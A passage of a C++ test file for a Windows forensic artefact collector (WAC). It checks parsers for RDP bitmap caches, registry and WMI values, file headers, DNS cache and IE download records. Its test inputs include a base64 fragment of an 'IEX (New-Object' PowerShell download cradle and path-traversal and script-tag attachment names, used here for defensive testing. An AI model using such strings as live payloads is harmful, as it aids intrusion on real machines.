		0xFF, 0x7E, 0xEF, 0xE9, 0x08, 0xAB, 0x21, 0xFF, 0xFF, 0xFF, 0xFF, 0xCB, 0x29, 0x00, 0x0C, 0x94,
		0x4A, 0x19, 0xFF, 0xFF, 0xFF, 0xFF, 0x8E, 0x42, 0xC8, 0x08, 0xAB, 0x21, 0xFF, 0xFF, 0xBF, 0xF7,
		0x09, 0x11, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x16, 0x9D, 0xFF, 0xFF, 0x77, 0xAD, 0xC8, 0x08,
		0xC8, 0x08, 0xFC, 0xDE, 0xFF, 0xFF, 0xD2, 0x6B, 0x00, 0x0C, 0x94, 0x50, 0x63, 0xFF, 0xFF, 0xBF,
		0xF7, 0x09, 0x11, 0xC8, 0x08, 0xC8, 0x08, 0x3D, 0xE7, 0xFF, 0xFF, 0xEF, 0x52, 0xC8, 0x08, 0xC8,
		0x08, 0xC8, 0x08, 0x1C, 0xDF, 0xFF, 0xFF, 0xB2, 0x6B, 0xC8, 0x08, 0xC8, 0x08, 0x16, 0x9D, 0xFF,
		0xFF, 0xF9, 0xB5, 0x0C, 0x60, 0x00, 0xC8, 0x08, 0x95, 0x77, 0xAD, 0xFF, 0xFF, 0xF9, 0xB5, 0xC8,
		0x08, 0xC8, 0x08, 0xC8, 0x08, 0x16, 0x9D, 0xFF, 0xFF, 0x16, 0x9D, 0xC8, 0x08, 0xC8, 0x08, 0xAB,
		0x21, 0xFF, 0xFF, 0xFF, 0xFF, 0xAB, 0x21, 0xC8, 0x08, 0xC8, 0x08, 0x10, 0x53, 0xFF, 0xFF, 0xBF,
		0xF7, 0x09, 0x11, 0x0B, 0x82, 0xFF, 0xFF, 0xC8, 0x08, 0xC0, 0x01, 0x37, 0xF7, 0x81, 0xBB, 0xD6,
		0x0B, 0x96, 0xE9, 0x08, 0x7E, 0xEF, 0xFF, 0xFF, 0xD2, 0x6B, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08,
		0xEF, 0x52, 0xFF, 0xFF, 0x3D, 0xE7, 0xC8, 0x08, 0xC8, 0x08, 0xD2, 0x6B, 0xFF, 0xFF, 0xBB, 0xD6,
		0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x4A, 0x19, 0xFF, 0xFF, 0xFF, 0xFF, 0xEF, 0x52, 0x00, 0x0A,
		0x96, 0x8E, 0x42, 0xFF, 0xFF, 0xFF, 0xFF, 0xEC, 0x29, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x09,
		0x11, 0xBF, 0xF7, 0xFF, 0xFF, 0xAB, 0x21, 0xC8, 0x08, 0xF9, 0xB5, 0xFF, 0xFF, 0xF6, 0x94, 0xC8,
		0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x7A, 0xCE, 0xFF, 0xFF, 0xD5, 0x94, 0x00, 0x0A, 0x96,
		0x95, 0x8C, 0xFF, 0xFF, 0x3D, 0xE7, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08,
		0xF9, 0xB5, 0xFF, 0xFF, 0xD2, 0x6B, 0x09, 0x11, 0xBF, 0xF7, 0xFF, 0xFF, 0xEF, 0x52, 0xC8, 0x08,
		0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x95, 0x8C, 0xFF, 0xFF, 0xBB, 0xD6, 0x00, 0x0A, 0x80, 0x01,
		0xBB, 0xD6, 0xFF, 0xFF, 0x16, 0x9D, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08,
		0xD2, 0x6B, 0xFF, 0xFF, 0xF9, 0xB5, 0xCF, 0x4A, 0xFF, 0xFF, 0xBF, 0xF7, 0x09, 0x11, 0xC8, 0x08,
		0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x8E, 0x42, 0xFF, 0xFF, 0xFF, 0xFF, 0xAB, 0x21, 0xC8, 0x08,
		0xC8, 0x08, 0x8E, 0x42, 0x16, 0x9D, 0x54, 0x84, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x54, 0x84,
		0x16, 0x9D, 0x1E, 0x98, 0xAB, 0x21, 0xFF, 0xFF, 0xFF, 0xFF, 0x0F, 0x53, 0xC8, 0x08, 0xC8, 0x08,
		0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xAB, 0x21, 0xFF, 0xFF, 0xBF, 0xF7, 0xD5, 0x94, 0xFF, 0xFF,
		0x3A, 0xC6, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x09, 0x11, 0xBF, 0xF7,
		0xFF, 0xFF, 0xD2, 0x6B, 0x6A, 0xC8, 0x08, 0x1E, 0x97, 0xD2, 0x6B, 0xFF, 0xFF, 0xFF, 0xFF, 0x4A,
		0x19, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xBB, 0xD6, 0xFF,
		0xFF, 0xDF, 0xFF, 0xFF, 0xFF, 0x33, 0x7C, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8,
		0x08, 0xC8, 0x08, 0xF9, 0xB5, 0xFF, 0xFF, 0xD5, 0x2B, 0xDE, 0x01, 0x00, 0x00, 0x00, 0x00, 0x01,
		0x84, 0xF9, 0xB5, 0xFF, 0xFF, 0x5A, 0xC6, 0xC8, 0x08, 0x06, 0x85, 0x95, 0x8C, 0xFF, 0xFF, 0xFF,
		0xFF, 0xFF, 0xFF, 0x0C, 0x32, 0x06, 0x88, 0x13, 0x7C, 0xFF, 0xFF, 0xBF, 0xF7, 0x09, 0x11, 0xC8,
		0x08, 0xC8, 0x08, 0xCB, 0x29, 0x29, 0x11, 0x00, 0x02, 0x84, 0x09, 0x11, 0xBF, 0xF7, 0xFF, 0xFF,
		0x33, 0x7C, 0x07, 0x85, 0x8E, 0x42, 0xFF, 0xFF, 0xFF, 0xFF, 0x7E, 0xEF, 0xC8, 0x08, 0x06, 0x89,
		0x0C, 0x32, 0xFF, 0xFF, 0xFF, 0xFF, 0x8E, 0x42, 0xC8, 0x08, 0x54, 0x84, 0xFF, 0xFF, 0xFC, 0xDE,
		0x09, 0x11, 0x00, 0x01, 0x84, 0xEF, 0x52, 0xFF, 0xFF, 0xFF, 0xFF, 0x4D, 0x3A, 0x07, 0x84, 0xE9,
		0x08, 0x7E, 0xEF, 0xFF, 0xFF, 0x77, 0xAD, 0x68, 0xC8, 0x08, 0x88, 0x7E, 0xEF, 0xFF, 0xFF, 0x95,
		0x8C, 0xC8, 0x08, 0xF9, 0xB5, 0xFF, 0xFF, 0xFF, 0xFF, 0x8A, 0x21, 0x00, 0x01, 0x84, 0x8A, 0x21,
		0x4D, 0x3A, 0x4D, 0x3A, 0xE9, 0x08, 0x68, 0xC8, 0x08, 0x83, 0xEC, 0x29, 0x4D, 0x3A, 0x8A, 0x21,
		0x08, 0x88, 0xEC, 0x29, 0x4D, 0x3A, 0xCC, 0x29, 0xC8, 0x08, 0xCC, 0x29, 0xD5, 0x94, 0x0F, 0x53,
		0xC8, 0x08, 0x00, 0x01, 0x60, 0x03, 0xC8, 0x08, 0x00, 0x60, 0x86, 0xC8, 0x08, 0xC8, 0x08, 0x30,
		0x5B, 0x13, 0x74, 0x16, 0x9D, 0x5A, 0xC6, 0xD0, 0x3B, 0xE3, 0x20, 0x01, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x66, 0xC8, 0x08, 0x85, 0x2D, 0x32, 0x0F, 0x53, 0xD2, 0x6B, 0x16, 0x9D, 0x19,
		0xBE, 0xD0, 0x3A, 0x03, 0x21, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x67, 0xC8, 0x08,
		0x84, 0xEC, 0x29, 0xCF, 0x4A, 0xB2, 0x6B, 0x16, 0x9D, 0xD0, 0x3B, 0x6E, 0x42, 0x01, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0xF3, 0x2D, 0x02, 0xC8, 0x08, 0x84, 0xC8, 0x08, 0xC8, 0x08, 0xC8,
		0x08, 0xC8, 0x08,
	};
	const std::vector<uint8_t> narrowTile = {
		0x7B, 0x02, 0x5A, 0xE7, 0x12, 0x4A, 0xB6, 0xFA, 0x20, 0x00, 0x40, 0x00, 0x19, 0x00, 0x00, 0x00,
		0x19, 0x00, 0x00, 0x00, 0xC0, 0x0C, 0xC8, 0x08, 0x84, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8,
		0x08, 0xF0, 0xDC, 0x07, 0x84, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08,
	};
	const size_t slot = 20 + 64 * 64 * 2;
	std::vector<uint8_t> file = textTile;
	file.resize(slot, 0);
	file.insert(file.end(), narrowTile.begin(), narrowTile.end());
	std::vector<RdpCacheTile> tiles;
	size_t unread = 0;
	check(decodeRdpBmcCache(file, tiles, unread) && tiles.size() == 2 && unread == 0, "bmc cache: two slots, two tiles");
	if (tiles.size() == 2) {
		Sha256Stream digest;
		digest.update(tiles[0].pixels.data(), tiles[0].pixels.size());
		check(tiles[0].width == 64 && tiles[0].height == 64
		      && digest.hexDigest() == L"9C99DF2D5DDB7505F23F01F6D51CD1553C74DB2A52D4662083106709A394B723",
		      "bmc cache: a tile of text, pixel for pixel as bmc-tools decodes it");
		bool blue = tiles[1].width == 32 && tiles[1].height == 64 && tiles[1].pixels.size() == 4u * 32 * 64;
		for (size_t i = 0; blue && i < tiles[1].pixels.size(); i += 4)
			blue = tiles[1].pixels[i] == 66 && tiles[1].pixels[i + 1] == 24 && tiles[1].pixels[i + 2] == 8 && tiles[1].pixels[i + 3] == 0xFF;
		check(blue, "bmc cache: a tile 32 pixels wide decoded with rows of 32, not 64");
	}
	// The data of a tile cut short, an order the codec has not, a length past the slot.
	std::vector<uint8_t> cut = textTile;
	cut[12] = 100;   // the length: 100 bytes of the 1135
	std::vector<uint8_t> unknownOrder = narrowTile;
	unknownOrder[20] = 0xA0;   // order 5 of the regular ones: none
	std::vector<uint8_t> tooLong = narrowTile;
	writeLittleEndian<uint32_t>(tooLong.data() + 12, (uint32_t)slot);
	for (const auto& forged : { cut, unknownOrder }) {
		tiles.clear();
		check(decodeRdpBmcCache(forged, tiles, unread) && tiles.empty() && unread == 1, "bmc cache: a forged tile decoded");
	}
	tiles.clear();
	check(!decodeRdpBmcCache(tooLong, tiles, unread) && tiles.empty(), "bmc cache: a length past the slot read");
	// A run longer than the tile: refused, nothing written past it.
	const uint8_t megaColorRun[] = { 0xF3, 0xFF, 0xFF, 0x34, 0x12 };
	std::vector<uint16_t> out;
	check(!rdpRleDecompress16(megaColorRun, sizeof megaColorRun, 64, 64, out) && out.size() == 64 * 64,
	      "bmc cache: a run of 65535 pixels in a tile of 4096");
	check(bmcBytesPerPixel(L"BCACHE22.BMC") == 2 && bmcBytesPerPixel(L"bcache24.bmc") == 0 && bmcBytesPerPixel(L"bcache2.bmc") == 0,
	      "bmc cache: only the depth measured is decoded");
}

/*! The tiles of a `.bmc` bitmap cache as WAC decodes them, one line each —
 *  index|width|height|SHA-256 of the BGRA pixels, rows from the top — for a
 *  confrontation with bmc-tools on a file of the test VM.
 *  @param path the cache
 *  @param folder where to write each tile as tile_<NNNN>.bmp, to look at it; nullptr for none
 *  @return 0 if the file has the layout */
int dumpBmcCache(const wchar_t* path, const wchar_t* folder) {
	std::vector<uint8_t> bytes;
	if (!readWholeFile(path, 512ull * 1024 * 1024, bytes)) return 2;
	std::vector<RdpCacheTile> tiles;
	size_t unread = 0;
	if (!decodeRdpBmcCache(bytes, tiles, unread)) return 1;
	std::printf("tiles=%zu unread=%zu\n", tiles.size(), unread);
	for (size_t i = 0; i < tiles.size(); ++i) {
		Sha256Stream digest;
		digest.update(tiles[i].pixels.data(), tiles[i].pixels.size());
		std::printf("%zu|%u|%u|%ls\n", i, tiles[i].width, tiles[i].height, digest.hexDigest().c_str());
		if (!folder) continue;
		wchar_t name[32];
		swprintf(name, 32, L"tile_%04zu.bmp", i);
		const std::vector<uint8_t> bmp = rdpTileBmp(tiles[i]);
		std::ofstream(std::filesystem::path(folder) / name, std::ios::binary).write(reinterpret_cast<const char*>(bmp.data()), (std::streamsize)bmp.size());
	}
	return 0;
}

/*! The modules of a running process, read through the handle WAC opens for
 *  them (query and memory read): the test's own process, whose first module
 *  is its executable. The rights asked for are checked under Sysmon, on the
 *  footprint clone; here, that the list is still read and in order. */
void processModulesOfOwnProcess() {
	PROCESSENTRY32W entry = {};
	entry.dwSize = sizeof(entry);
	entry.th32ProcessID = GetCurrentProcessId();
	wcscpy_s(entry.szExeFile, L"file_artefacts_test.exe");
	Process own(&entry);
	wchar_t self[MAX_PATH] = L"";
	const DWORD length = GetModuleFileNameW(nullptr, self, MAX_PATH);
	check(own.processModulesAccess == L"OK", "own process: its modules listed");
	check(!own.processModules.empty() && length && _wcsicmp(own.processModules.front().c_str(), self) == 0,
	      "own process: its first module is its executable");
	bool kernel32 = false;
	for (const std::wstring& m : own.processModules)
		kernel32 = kernel32 || (m.size() >= 12 && _wcsicmp(m.c_str() + m.size() - 12, L"kernel32.dll") == 0);
	check(kernel32, "own process: kernel32.dll among its modules");
	own.clear();
}

/*! The large registry values (registry_large_values.h): the entropy of known
 *  data, the head bounded by the value, a string's first characters, and a
 *  value named like a password, of which no byte is written. The walk of the
 *  hives is proved in the VM, on a witness of known size and content. */
void registryLargeValues() {
	std::vector<uint8_t> every(256);
	for (size_t i = 0; i < every.size(); ++i) every[i] = (uint8_t)i;
	const std::vector<uint8_t> same(4096, 'A');
	check(shannonEntropy(every.data(), every.size()) == 8.0 && shannonEntropy(same.data(), same.size()) == 0.0
	      && shannonEntropy(nullptr, 0) == 0.0,
	      "large registry values: entropy 8 for every byte once, 0 for one byte repeated or none");
	const FILETIME written = { 0x12345678, 0x01D00000 };
	std::vector<BYTE> binary(5000, 0x90);
	binary[0] = 'M'; binary[1] = 'Z';
	const LargeRegistryValue pe = describeLargeValue(L"SOFTWARE", L"", L"Classes\\x", L"blob", REG_BINARY, written, binary);
	check(pe.facts.size == 5000 && pe.facts.head.size() == LARGE_VALUE_HEAD_BYTES && pe.facts.head[0] == 'M' && pe.facts.head[1] == 'Z'
	      && pe.facts.textHead.empty() && pe.facts.sha256.size() == 64 && !pe.facts.secret,
	      "large registry values: a binary's size, its first 64 bytes, its SHA-256, no text");
	const Json o = pe.toJson();
	check(o.find(L"Head") && o.find(L"Head")->text().substr(0, 4) == L"4D5A" && o.find(L"Type")->text() == L"REG_BINARY"
	      && !o.find(L"SID") && !o.find(L"TextHead") && !o.find(L"HasPassword"),
	      "large registry values: the head in hexadecimal, no empty field");
	const std::wstring text = L"SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA";
	std::vector<BYTE> sz;
	for (int round = 0; round < 60; ++round)
		for (wchar_t c : text) { sz.push_back((BYTE)(c & 0xFF)); sz.push_back((BYTE)(c >> 8)); }
	sz.push_back(0); sz.push_back(0);
	sz.push_back('Z');   // an odd last byte: never read as half a character
	const LargeRegistryValue encoded = describeLargeValue(L"NTUSER.DAT", L"S-1-5-21-1-2-3-1001", L"Software\\x", L"", REG_SZ, written, sz);
	check(encoded.facts.textHead.size() == LARGE_VALUE_TEXT_CHARS && encoded.facts.textHead.compare(0, text.size(), text) == 0,
	      "large registry values: a string's first 128 characters");
	std::vector<BYTE> shortSz = { 'a', 0, 'b', 0, 0, 0, 'c', 0 };
	shortSz.resize(4096, 0);
	check(describeLargeValue(L"SOFTWARE", L"", L"k", L"v", REG_SZ, written, shortSz).facts.textHead == L"ab"
	      && describeLargeValue(L"SOFTWARE", L"", L"k", L"v", REG_MULTI_SZ, written, shortSz).facts.textHead.compare(0, 4, L"ab\nc") == 0,
	      "large registry values: a string ends at its null, a multi-string's strings one per line");
	const LargeRegistryValue secret = describeLargeValue(L"NTUSER.DAT", L"S-1-5-21-1-2-3-1001", L"Software\\x", L"ProxyPassword", REG_BINARY, written, binary);
	const Json hidden = secret.toJson();
	check(secret.facts.secret && secret.facts.head.empty() && !hidden.find(L"Head") && hidden.find(L"HasPassword") && hidden.find(L"Sha256")
	      && hidden.find(L"Size")->text() == L"5000",
	      "large registry values: a value named like a password, its size and fingerprint, never its bytes");
	const Json named = describeLargeValue(L"NTUSER.DAT", L"S-1-5-90-0-3", L"k", L"v", REG_BINARY, written, binary).toJson();
	check(named.find(L"SIDName") && named.find(L"SIDName")->text() == L"DWM-3",
	      "large registry values: a user hive's SID named by the shared table");
}

/*! The large WMI properties (wmi_large_values.h), on a class built here:
 *  a string measured as UTF-16, a byte array as its bytes, a number never;
 *  the bound met exactly; the instance's Name kept; the room counted. The
 *  repository's walk and the class defaults are proved in the VM. */
void wmiLargeValues() {
	CimClass c;
	c.name = L"WacWitness";
	c.properties = { { L"Name", 0x08, false, 0, 0 }, { L"Payload", 0x08, false, 1, 4 },
	                 { L"Blob", 0x11, true, 2, 8 }, { L"Count", 0x13, false, 3, 12 }, { L"Short", 0x08, false, 4, 16 } };
	const std::vector<const CimClass*> chain = { &c };
	Json blob = Json::arr();
	for (int i = 0; i < 2000; ++i) blob.push(Json::num(i % 256));
	const CimValues values = { { L"Name", Json::str(L"wac-witness") }, { L"Payload", Json::str(std::wstring(512, L'A')) },
	                           { L"Blob", blob }, { L"Count", Json::num(123456789u) }, { L"Short", Json::str(std::wstring(511, L'B')) } };
	std::vector<LargeWmiValue> out;
	uint64_t room = 100, leftOut = 0;
	collectLargeWmiValues(chain, values, {}, L"root\\cimv2", false, 1024, room, out, leftOut);
	check(out.size() == 2 && out[0].property == L"Payload" && out[0].facts.size == 1024 && out[0].cimType == L"string"
	      && out[0].facts.textHead == std::wstring(LARGE_VALUE_TEXT_CHARS, L'A') && out[0].instanceName == L"wac-witness"
	      && out[1].property == L"Blob" && out[1].facts.size == 2000 && out[1].cimType == L"uint8[]"
	      && out[1].facts.head.size() == LARGE_VALUE_HEAD_BYTES && out[1].facts.head[1] == 1 && out[1].facts.textHead.empty()
	      && room == 98 && leftOut == 0,
	      "large WMI values: a string as UTF-16 from the bound on, a byte array as its bytes, a number and a shorter string never");
	std::vector<LargeWmiValue> full;
	uint64_t none = 1, beyond = 0;
	collectLargeWmiValues(chain, values, {}, L"root\\cimv2", true, 1024, none, full, beyond);
	// An instance's value equal to its class's own default is the class's: not repeated.
	std::vector<LargeWmiValue> inheritedOut;
	uint64_t roomAgain = 100, beyondAgain = 0;
	collectLargeWmiValues(chain, values, { { L"Payload", Json::str(std::wstring(512, L'A')) } }, L"root\\cimv2", false, 1024,
	                      roomAgain, inheritedOut, beyondAgain);
	check(inheritedOut.size() == 1 && inheritedOut[0].property == L"Blob",
	      "large WMI values: an instance's value inherited from its class's default not written twice");
	const Json o = full.empty() ? Json::obj() : full[0].toJson();
	check(full.size() == 1 && beyond == 1 && o.find(L"Source") && o.find(L"Source")->text() == L"ClassDefault" && !o.find(L"Instance"),
	      "large WMI values: a class default without an instance's name, the properties beyond the room counted");
}

/*! A file's first bytes (file_headers.h), on attributes built here: a
 *  resident content, the first cluster of a non-resident one bounded by its
 *  valid data length, and the states that write no head — compressed,
 *  encrypted, sparse, never written, a run list not decoded. */
void fileHeads() {
	const uint32_t CLUSTER = 4096;
	std::vector<uint8_t> disk(CLUSTER * 3, 0);
	disk[CLUSTER * 2] = 'M'; disk[CLUSTER * 2 + 1] = 'Z';
	for (size_t i = 2; i < 100; ++i) disk[CLUSTER * 2 + i] = (uint8_t)i;
	std::vector<uint64_t> asked;
	auto read = [&](uint64_t lcn, uint8_t* out) {
		asked.push_back(lcn);
		if (lcn >= 3) return false;
		std::memcpy(out, disk.data() + lcn * CLUSTER, CLUSTER);
		return true;
	};
	DeletedData resident;
	resident.found = resident.resident = true;
	resident.residentBytes = { '%', 'P', 'D', 'F', '-', '1', '.', '7' };
	resident.size = 8;
	const FileHead small = readFileHead(resident, CLUSTER, read);
	check(small.state == L"Read" && small.head == resident.residentBytes && asked.empty(),
	      "file headers: a resident file's bytes, no cluster read");
	DeletedData big;
	big.found = big.runsDecoded = true;
	big.runs = { { 2, 1 }, { 0, 1 } };
	big.size = big.initializedSize = 6000;
	const FileHead pe = readFileHead(big, CLUSTER, read);
	check(pe.state == L"Read" && pe.head.size() == FILE_HEAD_BYTES && pe.head[0] == 'M' && pe.head[1] == 'Z' && pe.head[63] == 63
	      && asked == std::vector<uint64_t>{ 2 },
	      "file headers: the first 64 bytes of the first run's first cluster");
	big.initializedSize = 10;
	check(readFileHead(big, CLUSTER, read).head.size() == 10, "file headers: no byte beyond the valid data length");
	big.initializedSize = 0;
	check(readFileHead(big, CLUSTER, read).state == L"NotWritten", "file headers: a content never written, said");
	big.initializedSize = 6000;
	DeletedData compressed = big, encrypted = big, sparse = big, broken = big, absent;
	compressed.flags = 0x0001;
	encrypted.flags = 0x4000;
	sparse.runs = { { -1, 1 } };
	broken.runsDecoded = false;
	big.runs = { { 7, 1 } };
	check(readFileHead(compressed, CLUSTER, read).state == L"Compressed" && readFileHead(encrypted, CLUSTER, read).state == L"Encrypted"
	      && readFileHead(sparse, CLUSTER, read).state == L"Sparse" && readFileHead(broken, CLUSTER, read).state == L"Unreadable"
	      && readFileHead(absent, CLUSTER, read).state == L"NoData" && readFileHead(big, CLUSTER, read).state == L"Unreadable"
	      && readFileHead(compressed, CLUSTER, read).head.empty(),
	      "file headers: compressed, encrypted, sparse, undecoded, absent, unreadable: said, no head");
	check(wofCompressed({ L"Zone.Identifier", L"wofcompresseddata" }) && !wofCompressed({ L"Zone.Identifier" }) && !wofCompressed({}),
	      "file headers: a file compressed by WOF told by its stream, whatever its case");
}

int wmain(int argc, wchar_t** argv) {
	if ((argc == 3 || argc == 4) && std::wcscmp(argv[1], L"--bmc") == 0) return dumpBmcCache(argv[2], argc == 4 ? argv[3] : nullptr);
	processModulesOfOwnProcess();
	shimcacheWindows7();
	shimcacheVista();
	shimcacheServer2003();
	rdpBmcCache();
	shimcacheWindows8();
	shimcacheWindowsXp();
	prefetchVersion17();
	classicEventLog();
	evtxCdata();
	evtxDoubleAsWindows();
	wevtOffsetsNear4GiB();
	ieIndexRecordInsideAnOlder();
	xmlCdataAndAstralReference();
	jsonOnFullMedium();
	lsaStrings();
	systemWithoutClock();
	md5OfUnreadableFile();
	customDestinationCategoriesRead();
	userAssistXp();
	setupApiXp();
	recycleBinInfo2();
	jobFile();
	firewallXp();
	thumbsDb();
	destListVersion();
	powershell();
	setupapi();
	firewallLog();
	iisConfigurationAndLogs();
	iisApplicationData();
	webInstallationsFromTheirFiles();
	partitionTables();
	cmTraceLog();
	internetShortcut();
	recycleBin();
	hosts();
	errorReport();
	defender();
	defenderHistory();
	zoneIdentifier();
	registryLot2();
	securityDescriptors();
	ntfsVolumes();
	shortcutVolumeSerial();
	dpapiMasterKeys();
	userShellFolders();
	sqliteReader();
	prefetchReference();
	thumbcache();
	thumbcacheWindows7();
	mboxMail();
	check(plainExtension(L"report.PDF") == L"pdf" && plainExtension(L"..\\..\\Windows\\evil.exe") == L"exe"
	      && plainExtension(L"x.<script>") == L"" && plainExtension(L"noextension") == L"" && plainExtension(L"a.toolongext") == L""
	      && plainExtension(L"a.") == L"" && plainExtension(L"a.\u00e9t\u00e9") == L"",
	      "mail: an attachment's name gives at most a plain extension, never a path");
	check(to_hex(0x0BD30981u, 8, HexLetters::Upper) == L"0BD30981" && to_hex(0x200u, 8, HexLetters::Upper, true) == L"0x00000200"
	      && to_hex(0ULL, 1, HexLetters::Lower, true) == L"0x0" && to_hex((uint8_t)0xAB) == L"ab" && to_hex(-1, 1) == L"ffffffff",
	      "to_hex: the forms it replaced (%08X, 0x%08X, 0x%llx), two digits by default, a negative as its unsigned bits");
	chromiumHistory();
	check(urlValueNumber(L"url1") == 1 && urlValueNumber(L"URL25") == 25 && urlValueNumber(L"url") == 0
	      && urlValueNumber(L"url1a") == 0 && urlValueNumber(L"urlx") == 0 && urlValueNumber(L"url1234567890") == 0
	      && urlValueNumber(L"MRUList") == 0, "typed urls: url<N> numbered, anything else refused");
	firefoxHistory();
	loginsAndCookies();
	chromiumProfileWithoutHistory();
	browserExtensions();
	registryLargeValues();
	wmiLargeValues();
	fileHeads();
	check(dnsTypeName(1) == L"A" && dnsTypeName(28) == L"AAAA" && dnsTypeName(5) == L"CNAME" && dnsTypeName(12) == L"PTR"
	      && dnsTypeName(16) == L"TXT" && dnsTypeName(65) == L"HTTPS" && dnsTypeName(64) == L"SVCB" && dnsTypeName(99) == L"99",
	      "dns cache: record types named as windns.h and RFC 9460, another as its number");
	check(dnsStatusName(0) == L"Success" && dnsStatusName(9003) == L"NameError" && dnsStatusName(9501) == L"NoRecords"
	      && dnsStatusName(9002) == L"9002" && dnsSectionName(1) == L"Answer" && dnsSectionName(2) == L"Authority"
	      && dnsSectionName(3) == L"Additional" && dnsSectionName(4) == L"4",
	      "dns cache: WMI's status and section named, another as its number");
	{
		DnsCacheEntry fromApi;   // dnsapi gives a name and a type only: nothing else written
		fromApi.name = L"wac-test.invalid";
		fromApi.type = L"A";
		DnsCacheEntry fromWmi = fromApi;
		fromWmi.data = L"10.11.12.13";
		fromWmi.section = L"Answer";
		fromWmi.status = L"Success";
		fromWmi.timeToLive = 0;
		fromWmi.timeToLiveKnown = true;
		const Json api = fromApi.toJson(), wmi = fromWmi.toJson();
		check(api.members().size() == 2 && wmi.members().size() == 6 && wmi.find(L"TimeToLive")
		      && wmi.find(L"TimeToLive")->text() == L"0" && !wmi.find(L"RecordName"),
		      "dns cache: an entry writes what its source gave, a time to live of 0 included, no empty field");
	}
	{
		std::wstring user, page;
		check(splitWebCacheUrl(L"Visited: wac@https://x.invalid/a@b", user, page) && user == L"wac" && page == L"https://x.invalid/a@b"
		      && splitWebCacheUrl(L":2026090720260914: wac@:Host: Ce PC", user, page) && user == L"wac" && page == L":Host: Ce PC"
		      && !splitWebCacheUrl(L"https://x.invalid/", user, page) && !splitWebCacheUrl(L":20260907x: wac@y", user, page)
		      && !splitWebCacheUrl(L"Visited: nouser", user, page),
		      "webcache: history URLs split into user and page, others left whole");
	}
	{
		/* An iedownload record laid out as Internet Explorer 11 wrote it on the
		   test VMs: version 0x8C on Windows 11, 0x89 on Windows 8.1, where the
		   address and the strings come 8 bytes earlier. */
		auto blob = [](const std::wstring& last, uint8_t version = 0x8C) {
			const size_t shift = version == 0x89 ? 8 : 0;
			std::vector<uint8_t> b(0x158 - shift, 0);
			b[0] = version;
			b[0x50] = 23;                                       // the file's size
			// A sockaddr_in: AF_INET on 16 bits, port 8765 in network order, 127.0.0.1.
			b[0xA0 - shift] = 2; b[0xA2 - shift] = 0x22; b[0xA3 - shift] = 0x3D;
			b[0xA4 - shift] = 127; b[0xA7 - shift] = 1;
			for (const std::wstring& t : { std::wstring(L"text/plain"), std::wstring(L"C:\\Users\\wac\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Low\\IE\\0VDERP2C\\w[1].txt"),
			                               std::wstring(L"http://127.0.0.1:8765/w.txt"), last }) {
				for (wchar_t c : t) { b.push_back((uint8_t)c); b.push_back((uint8_t)(c >> 8)); }
				b.push_back(0); b.push_back(0);
			}
			return b;
		};
		Json saved = Json::obj(), unsaved = Json::obj();
		auto text = [](const Json& o, const wchar_t* k) { const Json* v = o.find(k); return v ? v->text() : std::wstring(); };
		check(decodeIeDownload(blob(L"C:\\Users\\wac\\Downloads\\w.txt"), saved) && text(saved, L"Url") == L"http://127.0.0.1:8765/w.txt"
		      && text(saved, L"TargetPath") == L"C:\\Users\\wac\\Downloads\\w.txt" && text(saved, L"FileSize") == L"23"
		      && text(saved, L"ServerAddress") == L"127.0.0.1" && text(saved, L"MimeType") == L"text/plain" && !saved.find(L"SuggestedName"),
		      "iedownload: a saved download — URL, path, size, server, MIME type");
		check(decodeIeDownload(blob(L"w.txt"), unsaved) && text(unsaved, L"SuggestedName") == L"w.txt" && !unsaved.find(L"TargetPath"),
		      "iedownload: not saved — only the name it would take");
		Json older = Json::obj(), unknown = Json::obj();
		check(decodeIeDownload(blob(L"C:\\Users\\wac\\Downloads\\w.txt", 0x89), older) && text(older, L"MimeType") == L"text/plain"
		      && text(older, L"ServerAddress") == L"127.0.0.1" && text(older, L"Url") == L"http://127.0.0.1:8765/w.txt"
		      && text(older, L"FileSize") == L"23",
		      "iedownload: the layout of Windows 8.1 (version 0x89) — MIME type, server, URL, size");
		check(!decodeIeDownload(blob(L"w.txt", 0x8A), unknown) && !unknown.find(L"Url"),
		      "iedownload: a version not measured refused, nothing emitted");
		const std::vector<uint8_t> whole = blob(L"C:\\Users\\wac\\Downloads\\w.txt");
		bool refused = true;
		for (size_t cut : { (size_t)0, (size_t)0x100, (size_t)0x158, whole.size() - 3 }) {
			GuardedCopy copy(std::vector<uint8_t>(whole.begin(), whole.begin() + cut), GuardSide::After);
			Json none = Json::obj();
			refused = refused && !decodeIeDownload(std::vector<uint8_t>(copy.data(), copy.data() + copy.size()), none) && !none.find(L"Url");
		}
		check(refused, "iedownload: a truncated record refused, nothing emitted");
	}
	{
		/* An RDP bitmap cache laid out as mstsc wrote it on the test VM: the
		   header, then a 2 x 1 tile and a 1 x 2 tile (64 x 64 and 64 x 32 there). */
		std::vector<uint8_t> cache = { 'R', 'D', 'P', '8', 'b', 'm', 'p', 0, 6, 0, 0, 0 };
		auto tile = [&](uint32_t key, uint16_t w, uint16_t h, uint8_t first) {
			for (int i = 0; i < 4; ++i) cache.push_back((uint8_t)(key >> (8 * i)));
